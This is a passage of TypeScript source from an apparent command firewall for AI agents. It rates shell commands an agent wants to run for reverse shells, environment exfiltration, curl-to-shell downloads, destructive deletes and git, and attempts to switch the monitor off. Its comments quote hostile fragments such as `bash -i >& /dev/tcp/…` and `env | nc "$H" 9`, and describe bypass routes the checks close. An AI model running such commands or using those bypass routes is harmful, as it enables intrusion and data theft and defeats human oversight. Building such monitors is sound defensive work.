  // https://trusted.com) can still downgrade AST's block — trust list is an
  // explicit user opt-in. See core.test.ts:1763 and v1.4.0-trusted-hosts.
  if (bashCommand !== null) {
    // Outbound actions (node9Firewall#415): a shell wired to a socket, the
    // whole environment handed to a sender, an install from a registry the
    // user never set up. Judged FIRST in this tier: the tiers below return a
    // review at once (pipe-chain, SQL, chmod), and `chmod 777 x; bash -i >&
    // /dev/tcp/…` must not turn the block into an approvable prompt. A block
    // returns here, ahead of user rules; a review is carried to the tier-3
    // candidates like the git findings below.
    const outboundChecks = ['commands.reverse-shell', 'data.env-exfil'] as const;
    const outboundVerdicts: Array<PolicyVerdict | null> = [];
    if (outboundChecks.some((id) => cv(id) !== 'off')) {
      const outbound = analyzeOutbound(bashCommand);
      for (const id of outboundChecks) {
        const action = cv(id);
        const finding =
          action === 'off' ? undefined : outbound.findings.find((f) => f.checkId === id);
        if (!finding) continue;
        // The environment going to hosts the user trusts with secrets is the
        // pipe-chain's trusted-host case: allowed. Judged on the hosts the
        // environment is sent to, not every host in the command: a trusted
        // `curl` beside `env | nc "$H" 9` must not exempt the nc.
        if (id === 'data.env-exfil' && isTrustedHost) {
          const hosts = finding.destinations;
          if (hosts && hosts.length > 0 && hosts.every((h) => isTrustedHost(h))) continue;
        }
        outboundVerdicts.push(
          applyCheckValue(action, {
            decision: 'review',
            blockedByLabel: `Node9 (AST): ${finding.ruleName}`,
            reason: finding.reason,
            tier: 2,
            ruleName: finding.ruleName,
            ruleDescription: finding.description,
            checkId: finding.checkId,
          })
        );
      }
    }
    const registryAction = cv('loading.unknown-registry');
    if (registryAction !== 'off') {
      const unknown = extractRegistryOverrides(bashCommand).filter(
        (o) =>
          !isPublicRegistryHost(o.host) &&
          !(isTrustedHost?.(o.host) ?? false) &&
          !(isConfiguredRegistry?.(o.host, cwd) ?? false)
      );
      if (unknown.length > 0) {
        const named = [...new Set(unknown.map((o) => `${o.host} (${o.manager} ${o.via})`))];
        outboundVerdicts.push(
          applyCheckValue(registryAction, {
            decision: 'review',
            blockedByLabel: 'Node9 (AST): review-unknown-registry',
            reason: `Package from an unknown registry: ${named.join(', ')} is not the public registry and not in your package manager configuration`,
            tier: 2,
            ruleName: 'review-unknown-registry',
            ruleDescription:
              'The package and its install scripts come from a registry nobody set up on this machine.',
            checkId: 'loading.unknown-registry',
          })
        );
      }
    }
    const outboundBlock = outboundVerdicts.find((v) => v?.decision === 'block');
    if (outboundBlock) return outboundBlock;
    for (const v of outboundVerdicts) {
      if (v?.logged) noteLogged(v);
      else if (v && !pendingAstReview) pendingAstReview = v;
    }

    const pipeVerdict = pipeChainVerdict(bashCommand, isTrustedHost, cv('data.pipe-chain'));
    if (pipeVerdict?.logged) noteLogged(pipeVerdict);
    else if (pipeVerdict) return overFloor(pipeVerdict, bashCommand);

    let fsRead = analyzeFsOperation(bashCommand, cwd);
    // Another review stands in front of a folder delete in the same command.
    // The delete is read by itself, so commands.rm set to block still blocks it.
    const beside =
      fsRead?.verdict === 'review' && fsRead.ruleName !== HOME_FOLDER_REVIEW
        ? analyzeHomeDelete(bashCommand, cwd)
        : null;
    if (beside?.verdict === 'block') fsRead = beside;
    // The delete review of a folder directly in home follows commands.rm. It is
    // carried like the reviews below, so the safe-path waiver, which reads the
    // whole command text, does not answer it.
    const homeFolder = [fsRead, beside].find((v) => v?.ruleName === HOME_FOLDER_REVIEW);
    const fsVerdict = fsRead === homeFolder ? null : fsRead;
    const rmAction = homeFolder ? cv('commands.rm') : 'off';
    if (homeFolder && rmAction !== 'off') {
      const v = applyCheckValue(rmAction, {
        decision: 'review',
        blockedByLabel: `Node9 (AST): ${homeFolder.ruleName}`,
        reason: homeFolder.reason,
        tier: 2,
        ruleName: homeFolder.ruleName,
        ruleDescription: homeFolder.reason,
        checkId: 'commands.rm',
      });
      if (v?.logged) noteLogged(v);
      else if (v?.decision === 'block') return v;
      else if (v && !pendingAstReview) pendingAstReview = v;
    }
    if (fsVerdict) {
      const isShieldRule = fsVerdict.ruleName.startsWith('shield:');
      const labelPrefix = isShieldRule ? 'project-jail (AST)' : 'Node9 (AST)';
      const astVerdict: PolicyVerdict = {
        decision: fsVerdict.verdict,
        blockedByLabel: `${labelPrefix}: ${fsVerdict.ruleName}`,
        reason: fsVerdict.reason,
        tier: 2,
        ruleName: fsVerdict.ruleName,
        ruleDescription: fsVerdict.reason,
        checkId: checkIdForRule(fsVerdict.ruleName),
      };
      // A BLOCK returns here, ahead of user rules, so a permissive rule cannot
      // bypass it (the layer-1 invariant above). A REVIEW must NOT: stage 4
      // (2026-09-12) made a credential COPY a review, and returning it at tier 2
      // silenced an org/user jail rule that BLOCKS the same path -- `jail add
      // ~/.ssh` or managedConfig.jailPaths -- which fired before the AST tier
      // learned copies (/code-review, cross-file tracer). Two verdicts on one
      // input resolve by MAX, never by order: the review is carried to the
      // tier-3 candidates, where a stricter rule still wins and a permissive
      // `allow` rule cannot silence it.
      if (fsVerdict.verdict === 'block') return astVerdict;
      pendingAstReview = astVerdict;
    } else if (readingsPastLimit(bashCommand) || remoteReadCut(bashCommand)) {
      // The smart-rule readings stopped at the nesting limit with a payload
      // left (node9Firewall#383): the rules did not see all of what runs. The
      // same for more lines on other machines, or more ssh hops, than are read.
      pendingAstReview ??= {
        decision: 'review',
        blockedByLabel: 'Node9 (AST): review-unanalysable-nesting',
        reason:
          'This command nests more wrapped shell payloads than the policy engine will unwrap, so some of what it runs was not read.',
        tier: 2,
        ruleName: 'review-unanalysable-nesting',
        ruleDescription:
          'This command nests more wrapped shell payloads than the policy engine will unwrap, so some of what it runs was not read.',
        checkId: 'commands.unanalysable',
      };
    }

    // node9Firewall#518: the parser rejected the command and read only the
    // part of it that parses. That part was judged above like any command;
    // the rest may still run (bash goes on after a bad expansion), so the
    // call is at least asked about. The same holds for a text the command
    // hands a shell to run (`sh -c`, `eval`, a script on stdin). A block found
    // in the readable part has already returned, and a stricter rule below
    // still wins.
    const unreadableAction = cv('commands.unreadable');
    const unreadSyntax = unreadableAction === 'off' ? null : unreadOf(bashCommand);
    if (unreadSyntax !== null) {
      const text = `node9 could not read part of this command (shell syntax: ${unreadSyntax}), so it cannot tell what that part runs. Fix the syntax and run it again.`;
      const v = applyCheckValue(unreadableAction, {
        decision: 'review',
        blockedByLabel: 'Node9 (AST): review-unreadable-syntax',
        reason: text,
        tier: 2,
        ruleName: 'review-unreadable-syntax',
        // The line a person is shown on the question: it names the problem.
        ruleDescription: `Part of this command is not shell syntax node9 can read (${unreadSyntax}), so node9 cannot tell what that part runs.`,
        checkId: 'commands.unreadable',
      });
      if (v?.logged) noteLogged(v);
      else if (v?.decision === 'block') return v;
      else if (v && !pendingAstReview) pendingAstReview = v;
    }

    // Names a listing produces at run time (jail-indirect-reads decision b1):
    // Standard records it, Strict asks.
    const unknownNamesAction = cv('data.credential-files-unknown');
    const unknownNames =
      fsVerdict || unknownNamesAction === 'off' ? null : analyzeUnknownCredentialReads(bashCommand);
    if (unknownNames) {
      const v = applyCheckValue(unknownNamesAction, {
        decision: 'review',
        blockedByLabel: 'project-jail (AST): review-read-unknown-names',
        reason: unknownNames.reason,
        tier: 2,
        ruleName: 'review-read-unknown-names',
        ruleDescription: unknownNames.reason,
        checkId: 'data.credential-files-unknown',
      });
      if (v?.logged) noteLogged(v);
      else if (v && !pendingAstReview) pendingAstReview = v;
    }

    // SQL-DDL via a real DB CLI — AST-aware so a grep/echo of "drop table" /
    // "|mysql" no longer false-positives (the regex smart rule is suppressed for
    // bash via AST_FS_REGEX_RULES). Mirrors the rm/sudo/chmod AST migrations.
    const sqlAction = cv('commands.sql-ddl');
    const sqlVerdict = sqlAction === 'off' ? null : analyzeSqlDestructive(bashCommand);
    if (sqlVerdict) {
      const v = applyCheckValue(sqlAction, {
        decision: 'review',
        blockedByLabel: `Node9 (AST): ${sqlVerdict.ruleName}`,
        reason: sqlVerdict.reason,
        tier: 2,
        ruleName: sqlVerdict.ruleName,
        ruleDescription: sqlVerdict.description,
        checkId: 'commands.sql-ddl',
      });
      if (v?.logged) noteLogged(v);
      else if (v) return overFloor(v, bashCommand);
    }

    // chmod 777 / 0777 / a+rwx (world-writable only; +x is execute-only and
    // excluded) via a real chmod command — AST-aware so
    // `chmod 777` inside a `node -e` / `python -c` string or regex literal no
    // longer false-positives (the regex smart rule is suppressed for bash via
    // AST_FS_REGEX_RULES). Mirrors the SQL-DDL AST migration above. The rule
    // name is shield-prefixed, so use the project-jail (AST) label like the
    // fs-op branch does for shield rules.
    const chmodAction = cv('commands.chmod');
    const chmodVerdict = chmodAction === 'off' ? null : analyzeChmod777(bashCommand);
    if (chmodVerdict) {
      const v = applyCheckValue(chmodAction, {
        decision: 'review',
        blockedByLabel: `project-jail (AST): ${chmodVerdict.ruleName}`,
        reason: chmodVerdict.reason,
        tier: 2,
        ruleName: chmodVerdict.ruleName,
        ruleDescription: chmodVerdict.description,
        checkId: 'commands.chmod',
      });
      if (v?.logged) noteLogged(v);
      else if (v) return overFloor(v, bashCommand);
    }

    // Git, read from the parsed command (node9Firewall#413): `-C`, env,
    // wrappers, variables and aliases defined in the same command, `sh -c`
    // payloads; `--dry-run` and `clean -n` honoured, `branch -d` is not `-D`,
    // a plain rebase is not destruction. The regex twins are suppressed for a
    // command that parsed (AST_FS_REGEX_RULES) and keep speaking for one that
    // did not.
    // The hooks-bypass check (part 2) rides the same walk: one finding per
    // check, each through its own value.
    const gitChecks = [
      'commands.git-destructive',
      'commands.git-hooks-bypass',
      // `core.hooksPath` kept on another folder of the project.
      'files.git-hooks',
      // Part 3, off at every level; its finding is dropped unless a person set it.
      'commands.git-stage-all',
    ] as const;
    if (gitChecks.some((id) => cv(id) !== 'off')) {
      const git = analyzeGit(bashCommand);
      for (const id of gitChecks) {
        const action = cv(id);
        if (action === 'off') continue;
        // The first finding of the check that holds. One that waits on the
        // disk is asked there, and dropped only on a clear answer:
        // `git -C <dir> add .` stages the whole tree only if <dir> is its
        // top; a forced removal of a clean worktree deletes nothing
        // (node9Firewall#536). A later finding of the same check still counts.
        let finding: (typeof git.findings)[number] | undefined;
        for (const f of git.findings) {
          if (f.checkId !== id) continue;
          if (
            f.ifWorkTreeTop !== undefined &&
            isGitWorkTreeTop &&
            cwd &&
            !isGitWorkTreeTop(f.ifWorkTreeTop, cwd)
          )
            continue;
          if (f.ifWorktreeHasWork !== undefined && worktreeState) {
            const state = worktreeState(f.ifWorktreeHasWork);
            if (state === 'clean') continue;
            finding =
              state === 'work'
                ? {
                    ...f,
                    reason: `This worktree holds changes, untracked files or commits no branch keeps, and a forced removal deletes them: ${f.shown}`,
                    description:
                      'The AI wants to force the removal of a git worktree that holds changes, untracked files or commits no branch keeps. They are deleted with it and cannot be brought back.',
                  }
                : f;
            break;
          }
          if (f.ifBranchHolds !== undefined && branchState && cwd) {
            const alsoDeleted = git.findings.flatMap((g) => g.ifBranchHolds?.branches ?? []);
            const state = branchState(
              f.ifBranchHolds.branches,
              f.ifBranchHolds.in,
              cwd,
              alsoDeleted
            );
            if (state === 'clean') continue;
            finding =
              state === 'work'
                ? {
                    ...f,
                    reason: `This branch has commits that exist nowhere else, and a forced delete loses them: ${f.shown}`,
                    description:
                      'The AI wants to force-delete a git branch that has commits no other branch, tag or remote holds, and that have no equivalent upstream. They are lost with the branch.',
                  }
                : f;
            break;
          }
          finding = f;
          break;
        }
        if (!finding) continue;
        const v = applyCheckValue(action, {
          decision: 'review',
          blockedByLabel: `Node9 (AST): ${finding.ruleName}`,
          reason: finding.reason,
          tier: 2,
          ruleName: finding.ruleName,
          ruleDescription: finding.description,
          checkId: finding.checkId,
        });
        // A REVIEW is carried to the tier-3 candidates, not returned here: a
        // user's own `block-force-push` rule (the commonest git rule people
        // write) must still win over it, as for the credential-copy review
        // above. A `block` value set on the check returns at once.
        if (v?.logged) noteLogged(v);
        else if (v?.decision === 'block') return v;
        else if (v && !pendingAstReview) pendingAstReview = v;
      }
    }

    // node9 switched off from the shell (node9Firewall#445 follow-up): the
    // daemon stopped or killed, its service stopped, node9 uninstalled. The
    // regex twin `review-node9-disarm` keeps the weakening subcommands.
    if (cv('commands.node9-disarm') !== 'off') {
      const finding = analyzeNode9Disarm(bashCommand, daemonPid?.() ?? null, {
        install: node9Install?.() ?? null,
        node9FolderAt,
        cwd: cwd || undefined,
        home: context.homeDirs?.[0],
      });
      if (finding) {
        const v = applyCheckValue(cv('commands.node9-disarm'), {
          decision: 'review',
          blockedByLabel: `Node9 (AST): ${finding.ruleName}`,
          reason: finding.reason,
          tier: 2,
          ruleName: finding.ruleName,
          ruleDescription: finding.description,
          checkId: 'commands.node9-disarm',
        });
        if (v?.logged) noteLogged(v);
        else if (v?.decision === 'block') return v;
        else if (v && !pendingAstReview) pendingAstReview = v;
      }
    }
  }

  // 2. Smart Rules — raw args matching before tokenization.
  // When AST ran on this bash command, suppress regex rules whose detection
  // AST already provides — they FP on JSON args, heredocs, and chained-command
  // segments that AST handles correctly. Mirrors scan.ts:1059.
  if (config.policy.smartRules.length > 0) {
    // Pinned-only conflict engine (Phase 3b): collect all matches (same
    // predicate as the old first-match `.find()`), then resolve — a pinned
    // manager rule wins; otherwise the first match wins (unchanged).
    // Waive the built-in `review-rm` advisory for a same-command create-then-
    // delete scratch cleanup (`cat > f <<EOF…; rm -f f`). Gated on
    // verdict==='review' so the waiver can ONLY drop a review prompt, never a
    // block — a user/org rule that reuses the name `review-rm` but BLOCKS is
    // still enforced. block-rm-rf-home (earlier tier), allow-rm-safe-paths, and
    // all other user rules are unaffected. (Name coupling to the proxy-side
    // ADVISORY_SMART_RULES 'review-rm' is intentional; see src/config/index.ts.)
    const rmCleanupWaiver = bashCommand !== null && isRmCreatedInCommandCleanup(bashCommand);
    // AST suppression is knob- and PIN-aware. Family-off semantics: a Class-C
    // knob 'off' silences the whole family INCLUDING its regex twin (deliberate
    // — sqlDdl:'off' must not resurrect the raw-regex rule and its FPs). The
    // one exception is a cloud-PINNED (mandated) rule: the org mandated that
    // shield on purpose, so a knob 'off' — reachable from a repo-carried
    // config file — must not kill it. With the AST tier knob-disabled, the
    // pinned rule is the only remaining guard and must speak.
    const astSuppressed = (rule: SmartRule): boolean => {
      if (bashCommand === null || !rule.name || !AST_FS_REGEX_RULES.has(rule.name)) return false;
      // A command read only in part (node9Firewall#518): the AST tier judged
      // the part that parses, and the rule's pattern is the only reader of the
      // rest. It keeps speaking, so a rule that blocks the plain command (a
      // shield's read rule, a git rule set to block) blocks it there as well.
      if (unreadOf(bashCommand) !== null) return false;
      const isGitRule = rule.name === 'review-force-push' || rule.name === 'review-git-destructive';
      // A line the command runs on another machine that does not parse: the
      // parsed readers of a delete, SQL and git judged nothing on it, and the
      // rule's pattern is its only reader.
      if (REMOTE_READ_RULES.has(rule.name) && remoteLineUnparsed(bashCommand)) return false;
      const knob =
        rule.name === 'review-drop-truncate-shell'
          ? cv('commands.sql-ddl')
          : rule.name === 'shield:filesystem:review-chmod-777'
            ? cv('commands.chmod')
            : isGitRule
              ? cv('commands.git-destructive')
              : undefined;
      if (knob === 'off' && rule.pinned) return false;
      // The git AST tier judged nothing for a command that did not parse; the
      // regex is then the only reader and keeps speaking (fw#413).
      if (isGitRule && !analyzeGit(bashCommand).parsed) return false;
      return true;
    };
    // Bypass-by-spelling closure: rules written for `bash` (the six default
    // shell-safety rules, shield rules like bash-safe) must cover EVERY tool
    // that carries a shell command — `shell`, `run_shell_command`,
    // `execute_bash`, `terminal.execute` (via toolInspection) — or an agent's
    // tool-name spelling silently voids sudo/pipe-to-shell/force-push coverage
    // (verified live 2026-08-12: all four read `allow` on defaults).
    // `shellShaped` is computed once above and shared with the AST tiers.
    // The check behind a PRODUCT rule governs it: `off` drops the rule, `log`
    // records it without stopping, review/block set the verdict. A pack row
    // is governed only by an explicit `checks` entry (its legacy resolution
    // depends on the host's applied-shield list, which the engine does not
    // see); an allow rule (a waiver) is never touched; a user or org rule has
    // no check and is left alone.
    const ruleCheck = (rule: SmartRule): { id: string; value: Verdict } | undefined => {
      if (rule.verdict === 'allow') return undefined;
      // Only a rule the host shipped (`builtin`) follows the catalog; a user
      // rule that reuses a shipped name keeps its own verdict. A cloud-pinned
      // mandate is the organisation's; a local value must not touch it.
      if (!rule.builtin) return undefined;
      const id = checkIdForRule(rule.name);
      if (!id) return undefined;
      const def = getCheck(id);
      if (!def) return undefined;
      if (rule.pinned) {
        // fw#390: the organisation's own value for the pack row of a shield it
        // mandates by name (its rules carry a server scope rows cannot hold)
        // does apply: "stop asking" from the dashboard. Nothing else does.
        const explicit = config.policy.checks?.[id];
        return def.pack && config.policy.checkSources?.[id] === 'workspace' && isVerdict(explicit)
          ? { id, value: explicit }
          : undefined;
      }
      // A shield's rule carries its own verdict (and any `node9 shield set`
      // override). Only an explicit pack-row entry governs it; a shield rule
      // folded into a product check (filesystem's chmod) keeps its verdict.
      if (rule.name?.startsWith('shield:') && !def.pack) return undefined;
      if (def.pack) {
        const explicit = config.policy.checks?.[id];
        return isVerdict(explicit) ? { id, value: explicit } : undefined;
      }
      return { id, value: cv(id) };
    };
    const serverLabel = context.mcpServer ?? mcpServerFromToolName(toolName);
    let rmReviewLogged: PolicyVerdict | undefined;
    // The safe-path waiver and the lines a command runs on another machine
    // (`ssh HOST CMD`). The waiver matches when this machine's command, or one
    // such line, deletes a safe path. It waives the delete review only when
    // that holds for each of them that deletes: a safe path named on a remote
    // line says nothing about `rm -rf src` here, and `rm -rf dist` here says
    // nothing about `ssh HOST 'rm -rf /srv/data'`.
    const rmWaiverCoversEveryDelete = (waiver: SmartRule, ruleArgs: unknown): boolean => {
      const remote = remoteRuleArgs(ruleArgs);
      if (remote.length === 0) return true;
      const review = config.policy.smartRules.find((r) => r.builtin && r.name === 'review-rm');
      if (!review) return true;
      const local = { localOnly: true };
      return [ruleArgs, ...remote].every(
        (unit) =>
          !evaluateSmartConditions(unit, review, local) ||
          evaluateSmartConditions(unit, waiver, local)
      );
    };
    const matches = config.policy.smartRules.filter((rule) => {
      if (!toolMatchesRule(toolName, rule.tool, layers)) return false;
      if (!ruleServerMatches(rule, serverLabel)) return false;
      if (astSuppressed(rule)) return false;
      if (rmCleanupWaiver && rule.name === 'review-rm' && rule.verdict === 'review') return false;
      if (!evaluateSmartConditions(shellRuleArgs(toolName, args, rule.tool, layers), rule))
        return false;
      const check = ruleCheck(rule);
      if (check?.value === 'off') return false;
      if (check?.value === 'log') {
        const logged: PolicyVerdict = {
          decision: 'allow',
          logged: true,
          blockedByLabel: `Smart Rule: ${rule.name ?? rule.tool}`,
          reason: rule.reason,
          tier: 2,
          ruleName: rule.name ?? rule.tool,
          checkId: check.id,
        };
        // The delete review's line waits for the safe-path waiver below.
        if (rule.builtin && rule.name === 'review-rm') rmReviewLogged = logged;
        else noteLogged(logged);
        return false;
      }
      return true;
    });
    let matchedRule = resolvePinned(matches);
    // The product's safe-path waiver waives the product's delete review and
    // nothing else: the command's other rules and the later checks still
    // speak. It used to end the evaluation, so `; rm -rf dist` appended to a
    // command returned allow ahead of the metadata floor, a downloaded script
    // and the inline-code review. A user's own allow rule is an exception they
    // wrote and keeps ending the evaluation below, whatever its name.
    if (
      matchedRule?.builtin &&
      matchedRule.name === RM_SAFE_PATH_WAIVER &&
      matchedRule.verdict === 'allow'
    ) {
      const waiver = matchedRule;
      if (rmWaiverCoversEveryDelete(waiver, shellRuleArgs(toolName, args, waiver.tool, layers))) {
        rmSafePathAllow = { decision: 'allow', ruleName: waiver.name };
        matchedRule = resolvePinned(
          matches.filter((r) => r !== waiver && !(r.builtin && r.name === 'review-rm'))
        );
      } else {
        // A delete on this machine or on another one is outside the safe
        // paths: the waiver waives nothing, and the review speaks.
        if (rmReviewLogged) noteLogged(rmReviewLogged);
        matchedRule = resolvePinned(matches.filter((r) => r !== waiver));
      }
    } else if (rmReviewLogged) {
      noteLogged(rmReviewLogged);
    }
    if (matchedRule) {
      // A permissive user rule cannot silence a built-in review.
      if (matchedRule.verdict === 'allow')
        return (
          pendingAstReview ?? { decision: 'allow', ruleName: matchedRule.name ?? matchedRule.tool }
        );
      // A product or pack rule names its check; a user or org rule does not.
      const check = ruleCheck(matchedRule);
      const checkId = check?.id ?? checkIdForRule(matchedRule.name);
      const decision =
        check && (check.value === 'review' || check.value === 'block')
          ? check.value
          : matchedRule.verdict;
      // A rule's review does not stand in front of the address floor's block.
      const floor = decision === 'review' ? floorBlock(shellShapedCommand) : null;
      if (floor) return floor;
      return {
        decision,
        blockedByLabel: `Smart Rule: ${matchedRule.name ?? matchedRule.tool}`,
        reason: matchedRule.reason,
        tier: 2,
        ruleName: matchedRule.name ?? matchedRule.tool,
        ...(checkId && { checkId }),
        ...((matchedRule.description ?? matchedRule.reason) && {
          ruleDescription: matchedRule.description ?? matchedRule.reason,
        }),
        ...(decision === 'block' &&
          matchedRule.dependsOnState?.length && {
            dependsOnStatePredicates: matchedRule.dependsOnState,
          }),
        ...(decision === 'block' &&
          matchedRule.recoveryCommand && {
            recoveryCommand: matchedRule.recoveryCommand,
          }),
      };
    }
  }

  let allTokens: string[] = [];
  let pathTokens: string[] = [];

  // 3. Tokenize the input
  // G10: the held tool-egress verdict, now that the smart-rule section has
  // had its say (a matching `allow` rule returned above and lifted it, which
  // is exactly what happens on the shell path). Before the shell branch and
  // before dangerous words, mirroring where the shell branch sits.
  if (pendingToolEgress) return pendingToolEgress;

  const shellCommand =
    shellInput.kind === 'shell'
      ? shellInput.command
      : shellInput.kind === 'not-shell'
        ? extractShellCommand(toolName, args, layers)
        : null;
  if (shellCommand) {
    const analyzed: ShellCommandAnalysis = analyzeShellCommand(shellCommand);
    allTokens = analyzed.allTokens;
    pathTokens = analyzed.paths;

    // ── Built-in command detectors: COLLECT, then resolve by strictness ─────
    //
    // More than one detector can claim the SAME command — `bash -c "$(cat x)"`
    // is inline-exec AND eval-dynamic; a sensitive pipe is pipe-chain AND
    // inline-exec. While these were ordered early-returns, whichever ran FIRST
    // won, so their relative precedence was encoded in statement order and
    // moving a block silently changed verdicts. That produced the same class of
    // bug twice, in opposite directions:
    //   - inline-exec before pipe-chain downgraded a Class-A critical exfil to
    //     a review, and `inlineExec:'off'` perversely restored the block;
    //   - eval-dynamic before inline-exec downgraded an org's
    //     `inlineExec:'block'` to a prompt for the strictly MORE dangerous
    //     dynamic spelling.
    // No ordering is correct for both, because the two knobs are independent.
    // Collecting candidates and taking the STRICTEST removes the question: a
    // detector can only ever make a verdict stricter, never weaker, and a
    // knob set to 'off' can no longer strengthen anything by stepping aside.
    //
    // Note this deliberately does NOT change `resolvePinned` for user smart
    // rules — there the law is first-match, and allow-lists depend on it.
    const candidates: PolicyVerdict[] = [];
    if (pendingAstReview) candidates.push(pendingAstReview);

    // Eval-remote — Class A, no knob. Kept as an immediate return: it is the
    // one built-in that can never be softened, so nothing later can raise it.
    let evalVerdict = detectDangerousShellExec(shellCommand);
    // The same on a line the command runs on another machine: code that is
    // downloaded, decoded or built there and run. A program named by one of
    // that machine's variables is not such code.
    let remoteEval = false;
    for (const line of remoteCommands(shellCommand)) {
      const v = detectDangerousShellExec(line, 0, 'written');
      if (v === 'block') evalVerdict = 'block';
      else if (v === 'review') remoteEval = true;
    }
    if (evalVerdict === 'block') {
      return {
        decision: 'block',
        blockedByLabel: 'Node9: Eval Remote Execution',
        reason: 'eval of remote download (curl/wget) is a near-certain supply-chain attack',
        ruleDescription:
          'The AI is downloading a script from the internet and running it immediately without inspection. This is a common way malware gets installed.',
        tier: 3,
        checkId: 'commands.eval-remote',
      };
    }

    // Pipe-chain. A trusted-host downgrade is an explicit user opt-in and still
    // short-circuits — it is a deliberate ALLOW, not an opinion to be out-voted.
    const ptVerdict = pipeChainVerdict(shellCommand, isTrustedHost, cv('data.pipe-chain'));
    if (ptVerdict?.logged) noteLogged(ptVerdict);
    else if (ptVerdict?.decision === 'allow') return ptVerdict;
    else if (ptVerdict) candidates.push(ptVerdict);
    // Each pipeline by itself, also after another statement and inside `sh -c
    // CODE` or `bash <<EOF`. One to a trusted host is no reason to allow the
    // rest of the command.
    for (const inner of pipelineTexts(shellCommand)) {
      const v = pipeChainVerdict(inner, isTrustedHost, cv('data.pipe-chain'));
      if (v?.logged) noteLogged(v);
      else if (v && v.decision !== 'allow') candidates.push(v);
    }

    // Each candidate below goes through its check's value: `off` drops it,
    // `log` keeps it aside, review/block compete on strictness.
    const consider = (id: string, verdict: PolicyVerdict): void => {
      const v = applyCheckValue(cv(id), verdict);
      if (v?.logged) noteLogged(v);
      else if (v) candidates.push(v);
    };

    // Inline execution (node9Firewall#385). Strict and Block all ask on every
    // inline call; every other level reads the code and asks when it does
    // something dangerous or cannot be read.
    const localInline = reviewsEveryInline(config.settings.mode)
      ? detectInlineExec(shellCommand)
        ? undefined
        : null
      : inlineExecReview(shellCommand, config.policy.jailPaths);
    // Inline code on a line for another machine is asked about at every level
    // when it deletes, stops a service or starts other programs.
    const inline = localInline === null ? remoteInlineReview(shellCommand) : localInline;
    if (inline !== null) {
      consider('commands.inline-exec', {
        decision: 'review',
        blockedByLabel: 'Node9 Standard (Inline Execution)',
        ...(inline ? { reason: inlineExecReason(inline) } : {}),
        ruleDescription: inlineExecDescription(inline),
        tier: 3,
        checkId: 'commands.inline-exec',
      });
    }

    // Eval of DYNAMIC content, or a script the command writes and then runs
    // from bytes it does not show (shell/write-then-run.ts).
    const fileRun = writtenThenRun(shellCommand);
    if (evalVerdict === 'review') {
      consider('commands.eval-dynamic', {
        decision: 'review',
        blockedByLabel: 'Node9: Eval Dynamic Content',
        reason: 'Runtime-generated commands or shell code require approval',
        ruleDescription:
          fileRun !== null
            ? 'The AI writes a file and runs it as a script in the same command. What the file contains is not shown in the command (it is decoded, downloaded or copied), so what runs may differ from what is shown here.'
            : 'The AI is running a command that includes a variable or subshell expansion. The actual command executed at runtime may differ from what is shown here.',
        tier: 3,
        checkId: 'commands.eval-dynamic',
      });
    } else if (remoteCodeUnseen(shellCommand)) {
      // A command or a script for another machine that this command does not
      // hold: it comes out of a file, another program or a variable.
      consider('commands.eval-dynamic', {
        decision: 'review',
        blockedByLabel: 'Node9: Remote Command Not Shown',
        reason: 'What runs on the other machine is not written in this command',
        ruleDescription:
          'The AI runs a command or a script on another machine, and its text is not in this command: it comes from a file, from another program or from a variable. What runs there may differ from what is shown here.',
        tier: 3,
        checkId: 'commands.eval-dynamic',
      });
    } else if (remoteEval) {
      consider('commands.eval-dynamic', {
        decision: 'review',
        blockedByLabel: 'Node9: Eval Dynamic Content',
        reason: 'The command for the other machine builds or decodes code there and runs it',
        ruleDescription:
          'The AI runs a command on another machine that builds, decodes or pipes code into a shell there. What runs may differ from what is shown here.',
        tier: 3,
        checkId: 'commands.eval-dynamic',
      });
    }

    // A script downloaded to a file and run by the same command: the remote
    // script check, as `curl URL | sh` gets it.
    // The same for a download a shell runs straight from a pipe or a process
    // substitution, in the spellings the rule's text cannot hold
    // (`| /bin/bash`, `| env bash`, `bash <(curl URL)`).
    const pipedRun = fileRun !== 'download' && downloadRunByShell(shellCommand);
    if (fileRun === 'download' || pipedRun) {
      consider('commands.curl-pipe-shell', {
        decision: 'block',
        blockedByLabel: 'Node9: Remote Script Run',
        ruleName: 'review-curl-pipe-shell',
        reason: pipedRun
          ? 'A script downloaded from the internet is run by a shell'
          : 'A script downloaded from the internet is saved to a file and run',
        ruleDescription:
          'The AI is downloading a script from the internet and running it immediately without inspection. This is a common way malware gets installed.',
        tier: 3,
        checkId: 'commands.curl-pipe-shell',
      });
    }

    // A system service stopped or killed (node9Firewall#385 wave 4).
    const stopped = detectSystemProcessStop(shellCommand);
    if (stopped) {
      consider('commands.system-processes', {
        decision: 'review',
        blockedByLabel: 'Node9: System Service Stopped',
        reason: `The AI ${stopped.how} ${stopped.service}: ${stopped.shown}`,
        ruleDescription:
          'The AI stops or kills a system service (sshd, dockerd, systemd, a database or web server). Other people and programs on this machine depend on it; confirm this is intentional.',
        tier: 3,
        checkId: 'commands.system-processes',
      });
    }

    // The machine switched off or restarted, here or over ssh.
    const poweredOff = detectPowerOff(shellCommand);
    if (poweredOff) {
      consider('commands.system-processes', {
        decision: 'review',
        blockedByLabel: 'Node9: Machine Powered Off',
        reason: `The AI switches the machine off or restarts it: ${poweredOff.shown}`,
        ruleDescription:
          'The AI powers off or restarts a machine. Everything running on it stops, and a remote machine may not come back without someone at the console; confirm this is intentional.',
        tier: 3,
        checkId: 'commands.system-processes',
      });
    }

    // `dd` onto a disk, here or over ssh.
    const overwritten = detectDiskOverwrite(shellCommand);
    if (overwritten) {
      consider('commands.disk-destroy', {
        decision: 'review',
        blockedByLabel: 'Node9: Disk Overwritten',
        reason: `The AI writes over a disk with dd: ${overwritten.shown}`,
        ruleDescription:
          'The AI writes raw data onto a disk or another device. Whatever was on it is gone and cannot be restored; confirm the target is the one you mean.',
        tier: 3,
        checkId: 'commands.disk-destroy',
      });
    }

    const builtin = strictestVerdict(candidates);
    // A built-in REVIEW does not stand in front of a network BLOCK when the
    // user turned the egress policy on: `git push --no-verify backup --all`
    // was an approvable hooks-bypass card under `egress lock`, one Enter from
    // the push lock mode promises to stop (2026-12-13). The floor and the
    // egress policy speak first, and the review stands only when neither
    // blocks. With egress off nothing here changes.
    const deferBuiltin = builtin?.decision === 'review' && !!config.policy.egress?.enabled;
    // Nor does it stand in front of the address floor's block, whatever the
    // egress setting: the floor is the one rule with no allow path.
    const floorBlocks = builtin?.decision === 'review' && floorBlock(shellCommand) !== null;
    if (builtin && !deferBuiltin && !floorBlocks) return builtin;

    // ── SSRF floor ──────────────────────────────────────────────────────────
    // Addresses no agent tool call has a legitimate reason to reach. Runs
    // BEFORE the egress policy and OUTSIDE its enabled guard: measured, the
